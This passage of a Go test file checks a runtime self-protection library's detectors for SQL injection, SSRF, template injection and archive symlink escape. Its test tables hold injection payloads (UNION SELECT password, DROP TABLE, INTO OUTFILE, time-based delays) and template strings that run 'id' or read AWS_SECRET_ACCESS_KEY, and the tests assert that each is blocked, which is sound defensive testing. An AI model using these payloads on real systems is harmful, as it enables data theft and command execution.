	overwriteZip := buildZipFile(t, []zipEntry{
		{name: "esc", body: "PWNED_PREPLANTED_ZIP", mode: 0o644},
	})
	if err := detectors.SafeExtractZip(reqCtx, eng, overwriteZip, prePlantedDir); !raspctx.IsBlocked(err) {
		t.Fatalf("expected ZIP write onto pre-planted chained symlink to be blocked, got err=%v", err)
	}
	if got, err := os.ReadFile(outsideFile); err != nil || string(got) != "UNTOUCHED" {
		t.Fatalf("pre-planted chained symlink modified outside.txt! got=%q err=%v", string(got), err)
	}
}

type spySQLEvaluator struct {
	mu       sync.Mutex
	calls    int
	dialects []raspctx.SQLDialect
	queries  []string
}

func (s *spySQLEvaluator) EvalSQL(
	_ context.Context,
	_ *raspctx.RequestScope,
	dialect raspctx.SQLDialect,
	query string,
	_ bool,
) (raspctx.Verdict, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	s.calls++
	s.dialects = append(s.dialects, dialect)
	s.queries = append(s.queries, query)
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func (s *spySQLEvaluator) EvalCommand(context.Context, *raspctx.RequestScope, string, []string, bool) (raspctx.Verdict, error) {
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func (s *spySQLEvaluator) EvalFileAccess(context.Context, *raspctx.RequestScope, string, bool, string) (raspctx.Verdict, error) {
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func TestEndToEndSQLFastPathHardeningAndDialect(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "sql-h03-svc"})
	spy := &spySQLEvaluator{}

	disqualifiedQueries := []struct {
		name  string
		query string
	}{
		{name: "semicolon", query: "SELECT id FROM users WHERE id = $1; DROP TABLE users"},
		{name: "union", query: "SELECT id FROM users WHERE id = $1 UNION SELECT password FROM admin"},
		{name: "union_mixed_case", query: "SELECT id FROM users WHERE id = $1 uNiOn SELECT 1"},
		{name: "into_outfile", query: "SELECT id FROM users WHERE id = $1 INTO OUTFILE '/tmp/dump'"},
		{name: "into_outfile_tabs", query: "SELECT id FROM users WHERE id = $1 into\t\n outfile '/tmp/dump'"},
		{name: "sleep", query: "SELECT id FROM users WHERE id = $1 AND SLEEP(5)"},
		{name: "pg_sleep", query: "SELECT id FROM users WHERE id = $1 AND pg_sleep(5)"},
		{name: "benchmark", query: "SELECT id FROM users WHERE id = $1 AND BENCHMARK(100000,MD5(1))"},
		{name: "waitfor", query: "SELECT id FROM users WHERE id = $1 WAITFOR DELAY '0:0:5'"},
		{name: "order_by", query: "SELECT id FROM users WHERE id = $1 ORDER BY created_at"},
		{name: "order_by_newline", query: "SELECT id FROM users WHERE id = $1 order\n  by created_at"},
		{name: "block_comment", query: "SELECT id FROM users WHERE id = $1 /* comment */"},
		{name: "line_comment", query: "SELECT id FROM users WHERE id = $1 -- comment"},
		{name: "hash_comment_non_mysql", query: "SELECT id FROM users WHERE id = $1 # comment"},
	}

	for _, tc := range disqualifiedQueries {
		t.Run(tc.name, func(t *testing.T) {
			hitsBefore := sinks.FastPathHits.Load()
			callsBefore := spy.calls
			snapBefore, err := eng.Health(ctx)
			if err != nil {
				t.Fatalf("Health before: %v", err)
			}

			// Even with parameterized=true, ANSI dialect, and NO RequestScope ParamValues,
			// suspicious SQL MUST bypass fast-path and enter Wasm / evaluator!
			if err := sinks.CheckSQL(ctx, spy, raspctx.SQLDialectANSI, tc.query, true); err != nil {
				t.Fatalf("spy CheckSQL error: %v", err)
			}
			if err := sinks.CheckSQL(ctx, eng, raspctx.SQLDialectANSI, tc.query, true); err != nil && !raspctx.IsBlocked(err) {
				t.Fatalf("unexpected non-block error: %v", err)
			}

			if sinks.FastPathHits.Load() != hitsBefore {
				t.Fatalf("query %q erroneously hit fast-path!", tc.query)
			}
			if spy.calls != callsBefore+1 {
				t.Fatalf("query %q did not invoke SQLEvaluator!", tc.query)
			}
			snapAfter, err := eng.Health(ctx)
			if err != nil {
				t.Fatalf("Health after: %v", err)
			}
			if snapAfter.TotalEvaluations <= snapBefore.TotalEvaluations {
				t.Fatalf("query %q did not enter Wasm evaluation!", tc.query)
			}
		})
	}

	// Verify SQL dialect propagation through GuardSQL, WithSQLDialect, SetDefaultSQLDialect, and WrapConnector.
	prevDefault := sinks.Default()
	prevDialect := sinks.DefaultSQLDialect()
	t.Cleanup(func() {
		sinks.SetDefaultEvaluator(prevDefault)
		sinks.SetDefaultSQLDialect(prevDialect)
	})
	sinks.SetDefaultEvaluator(spy)
	sinks.SetDefaultSQLDialect(raspctx.SQLDialectMSSQL)

	spy.dialects = nil
	if err := sinks.GuardSQL(ctx, "SELECT 1", false); err != nil {
		t.Fatalf("GuardSQL default dialect: %v", err)
	}
	pgCtx := sinks.WithSQLDialect(ctx, raspctx.SQLDialectPostgres)
	if err := sinks.GuardSQL(pgCtx, "SELECT 1", false); err != nil {
		t.Fatalf("GuardSQL context dialect: %v", err)
	}
	if err := sinks.GuardSQLWithDialect(ctx, raspctx.SQLDialectSQLite, "SELECT 1", false); err != nil {
		t.Fatalf("GuardSQLWithDialect: %v", err)
	}

	// Driver wrapper with ANSI inherits per-context dialect, while explicit MySQL stays MySQL.
	fakeDrv := &fakeSQLDriver{}
	dbCtxDialect := sql.OpenDB(sinks.WrapConnector(&fakeSQLConnector{drv: fakeDrv}, spy, raspctx.SQLDialectANSI))
	defer func() { _ = dbCtxDialect.Close() }()
	rows, err := dbCtxDialect.QueryContext(pgCtx, "SELECT 1")
	if err != nil {
		t.Fatalf("dbCtxDialect query: %v", err)
	}
	_ = rows.Close()

	dbMySQL := sql.OpenDB(sinks.WrapConnector(&fakeSQLConnector{drv: fakeDrv}, spy, raspctx.SQLDialectMySQL))
	defer func() { _ = dbMySQL.Close() }()
	rows, err = dbMySQL.QueryContext(pgCtx, "SELECT 1")
	if err != nil {
		t.Fatalf("dbMySQL query: %v", err)
	}
	_ = rows.Close()

	wantDialects := []raspctx.SQLDialect{
		raspctx.SQLDialectMSSQL,
		raspctx.SQLDialectPostgres,
		raspctx.SQLDialectSQLite,
		raspctx.SQLDialectPostgres,
		raspctx.SQLDialectMySQL,
	}
	if len(spy.dialects) != len(wantDialects) {
		t.Fatalf("recorded dialects = %v, want %v", spy.dialects, wantDialects)
	}
	for i, want := range wantDialects {
		if spy.dialects[i] != want {
			t.Fatalf("dialect[%d] = %v, want %v", i, spy.dialects[i], want)
		}
	}
}

type ssrfObservation struct {
	requestID   string
	hostOrURL   string
	resolvedIPs []string
	port        uint16
}

type spySSRFEvaluator struct {
	mu           sync.Mutex
	observations []ssrfObservation
	block        bool
}

func (s *spySSRFEvaluator) EvalSSRF(
	_ context.Context,
	scope *raspctx.RequestScope,
	hostOrURL string,
	resolvedIPs []string,
	port uint16,
) (raspctx.Verdict, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	reqID := ""
	if scope != nil {
		reqID = scope.RequestID
	}
	ipsCopy := append([]string(nil), resolvedIPs...)
	s.observations = append(s.observations, ssrfObservation{
		requestID:   reqID,
		hostOrURL:   hostOrURL,
		resolvedIPs: ipsCopy,
		port:        port,
	})
	if s.block {
		return raspctx.Verdict{
			Action:     raspctx.VerdictBlockRequest,
			HTTPStatus: 403,
			Flags:      raspctx.VerdictFlagShouldBlock,
			RuleID:     "ssrf.spy_block",
		}, nil
	}
	return raspctx.Verdict{Action: raspctx.VerdictAllow}, nil
}

func TestEndToEndSSRFReusedDialerControlContextAndAllowedHosts(t *testing.T) {
	ctx := t.Context()

	// Start a local loopback listener to exercise net.Dialer.ControlContext.
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	if err != nil {
		t.Fatalf("listen loopback: %v", err)
	}
	defer func() { _ = ln.Close() }()

	// 1. Reuse ONE SafeDialer constructed with a stale context across two distinct request contexts.
	spy := &spySSRFEvaluator{block: true}
	staleCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "stale-ctor-req"})
	reusedDialer := detectors.SafeDialer(spy, staleCtx, detectors.WithDialTimeout(2*time.Second))

	reqCtx1 := detectors.WithSSRFTargetHost(
		raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "req-alpha"}),
		"alpha.internal",
	)
	reqCtx2 := detectors.WithSSRFTargetHost(
		raspctx.WithRequestScope(ctx, &raspctx.RequestScope{RequestID: "req-beta"}),
		"beta.internal",
	)

	if conn, err := reusedDialer.DialContext(reqCtx1, "tcp", ln.Addr().String()); !raspctx.IsBlocked(err) {
		if conn != nil {
			_ = conn.Close()
		}
		t.Fatalf("expected reqCtx1 dial to be blocked by spy, got err=%v", err)
	}
	if conn, err := reusedDialer.DialContext(reqCtx2, "tcp", ln.Addr().String()); !raspctx.IsBlocked(err) {
		if conn != nil {
			_ = conn.Close()
		}
		t.Fatalf("expected reqCtx2 dial to be blocked by spy, got err=%v", err)
	}

	if len(spy.observations) != 2 {
		t.Fatalf("expected 2 ControlContext observations, got %d", len(spy.observations))
	}
	if spy.observations[0].requestID != "req-alpha" || spy.observations[0].hostOrURL != "alpha.internal" ||
		len(spy.observations[0].resolvedIPs) != 1 || spy.observations[0].resolvedIPs[0] != "127.0.0.1" {
		t.Fatalf("unexpected observation[0]: %+v", spy.observations[0])
	}
	if spy.observations[1].requestID != "req-beta" || spy.observations[1].hostOrURL != "beta.internal" ||
		len(spy.observations[1].resolvedIPs) != 1 || spy.observations[1].resolvedIPs[0] != "127.0.0.1" {
		t.Fatalf("unexpected observation[1]: %+v", spy.observations[1])
	}

	// 2. Verify SafeTransport propagates original hostname so policy allowed_hosts works
	// alongside post-DNS IP checks on a real Wasm engine.
	eng := newTestEngine(t, rasp.Config{
		ServiceName:              "ssrf-allowlist-svc",
		AllowUnsignedLocalPolicy: true,
		InitialPolicyJSON: `{
			"version": 1,
			"mode": "compatible",
			"ssrf_policy": {
				"block_imds": true,
				"block_loopback": true,
				"block_link_local": true,
				"block_private_rfc1918": true,
				"allowed_hosts": ["localhost"]
			}
		}`,
	})

	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("allowed-ok"))
	}))
	defer srv.Close()

	_, portStr, err := net.SplitHostPort(srv.Listener.Addr().String())
	if err != nil {
		t.Fatalf("split test server addr: %v", err)
	}

	client := detectors.SafeHTTPClient(eng)

	// Hostname "localhost" is in allowed_hosts -> must succeed even though post-DNS IP is loopback.
	reqAllow, _ := http.NewRequestWithContext(reqCtx1, http.MethodGet, "http://localhost:"+portStr+"/", nil)
	resp, err := client.Do(reqAllow)
	if err != nil {
		t.Fatalf("expected allowed_hosts=localhost to pass SafeTransport post-DNS check, got err=%v", err)
	}
	_ = resp.Body.Close()
	if resp.StatusCode != http.StatusOK {
		t.Fatalf("expected 200 OK for allowed host, got %d", resp.StatusCode)
	}

	// Literal IP "127.0.0.1" is NOT in allowed_hosts -> must still be blocked post-DNS!
	reqDeny, _ := http.NewRequestWithContext(reqCtx2, http.MethodGet, "http://127.0.0.1:"+portStr+"/", nil)
	respDeny, err := client.Do(reqDeny)
	if respDeny != nil {
		_ = respDeny.Body.Close()
	}
	if !raspctx.IsBlocked(err) {
		t.Fatalf("expected non-allowlisted 127.0.0.1 to remain blocked, got err=%v", err)
	}
}

func TestEndToEndTemplateVariableNodeAndCustomDelims(t *testing.T) {
	ctx := t.Context()
	eng := newTestEngine(t, rasp.Config{ServiceName: "tmpl-h13-svc"})
	reqCtx := raspctx.WithRequestScope(ctx, &raspctx.RequestScope{
		RequestID:   "tmpl-var-1",
		Route:       "/render",
		ParamValues: []string{"<% .Title %>"},
	})

	blockedTemplates := []struct {
		name string
		src  string
	}{
		{name: "var_assign_exec", src: `{{$x := .}}{{$x.Exec "id"}}`},
		{name: "root_dollar_secret", src: `{{$.Secret}}`},
		{name: "root_dollar_nested_password", src: `{{$.App.Password}}`},
		{name: "var_getenv_in_with", src: `{{with $e := .}}{{$e.Getenv "AWS_SECRET_ACCESS_KEY"}}{{end}}`},
	}
	for _, tc := range blockedTemplates {
		t.Run(tc.name, func(t *testing.T) {
			err := detectors.CheckTemplate(reqCtx, eng, tc.src)
			if !raspctx.IsBlocked(err) {
				t.Fatalf("expected template %q to return BlockedError, got err=%v", tc.src, err)
			}
		})
	}

	// Custom delimiters: dangerous variable method, sensitive root field, and tainted injection must block.
	if err := detectors.CheckTemplateWithDelims(reqCtx, eng, `<% $x := . %><% $x.Exec "id" %>`, "<%", "%>"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected custom-delim variable Exec to return BlockedError, got err=%v", err)
	}
	if err := detectors.CheckTemplateWithDelims(reqCtx, eng, `<% $.Secret %>`, "<%", "%>"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected custom-delim $.Secret to return BlockedError, got err=%v", err)
	}
	if err := detectors.CheckTemplateWithDelims(reqCtx, eng, `Hello <% .Title %>`, "<%", "%>"); !raspctx.IsBlocked(err) {
		t.Fatalf("expected custom-delim tainted injection to return BlockedError, got err=%v", err)
	}

	// Safe custom-delimiter template must be allowed.
	if err := detectors.CheckTemplateWithDelims(ctx, eng, `Hello <% $name := .Name %><% $name %>`, "<%", "%>"); err != nil {
		t.Fatalf("expected safe custom-delim template to pass, got err=%v", err)
	}
}

// --- Test Helpers: Minimal In-Memory database/sql/driver & Archive Builders ---

type fakeSQLDriver struct {
	execCount atomic.Int32
}

func (d *fakeSQLDriver) Open(string) (driver.Conn, error) {
	return &fakeSQLConn{drv: d}, nil
}

type fakeSQLConnector struct {
	drv *fakeSQLDriver
}

func (c *fakeSQLConnector) Connect(context.Context) (driver.Conn, error) {
	return &fakeSQLConn{drv: c.drv}, nil
}

func (c *fakeSQLConnector) Driver() driver.Driver {
	return c.drv
}

type fakeSQLConn struct {
	drv *fakeSQLDriver
}

func (c *fakeSQLConn) Prepare(string) (driver.Stmt, error) { return &fakeSQLStmt{drv: c.drv}, nil }
func (c *fakeSQLConn) Close() error                        { return nil }
func (c *fakeSQLConn) Begin() (driver.Tx, error)           { return nil, errors.New("no tx") }
func (c *fakeSQLConn) QueryContext(context.Context, string, []driver.NamedValue) (driver.Rows, error) {
	c.drv.execCount.Add(1)
	return &fakeSQLRows{}, nil
}

type fakeSQLStmt struct {
	drv *fakeSQLDriver
}

func (s *fakeSQLStmt) Close() error  { return nil }
func (s *fakeSQLStmt) NumInput() int { return -1 }
func (s *fakeSQLStmt) Exec([]driver.Value) (driver.Result, error) {
	s.drv.execCount.Add(1)
	return driver.RowsAffected(1), nil
}
func (s *fakeSQLStmt) Query([]driver.Value) (driver.Rows, error) {
	s.drv.execCount.Add(1)
	return &fakeSQLRows{}, nil
}

type fakeSQLRows struct{}

func (r *fakeSQLRows) Columns() []string         { return []string{"id"} }
func (r *fakeSQLRows) Close() error              { return nil }
func (r *fakeSQLRows) Next([]driver.Value) error { return io.EOF }

type zipEntry struct {
	name string
	body string
	mode os.FileMode
}

func buildZipFile(t *testing.T, entries []zipEntry) string {
	t.Helper()
	path := filepath.Join(t.TempDir(), "test.zip")
	f, err := os.Create(path)
	if err != nil {
		t.Fatalf("create zip: %v", err)
	}
	zw := zip.NewWriter(f)
	for _, e := range entries {
		hdr := &zip.FileHeader{
			Name:   e.name,
			Method: zip.Deflate,
		}
		hdr.SetMode(e.mode)
		w, err := zw.CreateHeader(hdr)
		if err != nil {
			t.Fatalf("zip create header %q: %v", e.name, err)
		}
		if _, err := io.WriteString(w, e.body); err != nil {
			t.Fatalf("zip write %q: %v", e.name, err)
		}
	}
	if err := zw.Close(); err != nil {
		t.Fatalf("close zip writer: %v", err)
	}
	if err := f.Close(); err != nil {
		t.Fatalf("close zip file: %v", err)
	}
	return path
}

type tarEntry struct {
	name     string
	body     string
	linkname string
	typeflag byte
	mode     int64
}

func buildTarBytes(t *testing.T, entries []tarEntry) []byte {
	t.Helper()
	var buf bytes.Buffer
	tw := tar.NewWriter(&buf)
	for _, e := range entries {
		hdr := &tar.Header{
			Name:     e.name,
			Mode:     e.mode,
			Size:     int64(len(e.body)),
			Typeflag: e.typeflag,
			Linkname: e.linkname,
		}
		if err := tw.WriteHeader(hdr); err != nil {
			t.Fatalf("tar write header %q: %v", e.name, err)
		}
		if len(e.body) > 0 {
			if _, err := io.WriteString(tw, e.body); err != nil {
				t.Fatalf("tar write body %q: %v", e.name, err)
			}
		}
	}
	if err := tw.Close(); err != nil {
		t.Fatalf("close tar writer: %v", err)
	}
	return buf.Bytes()
}
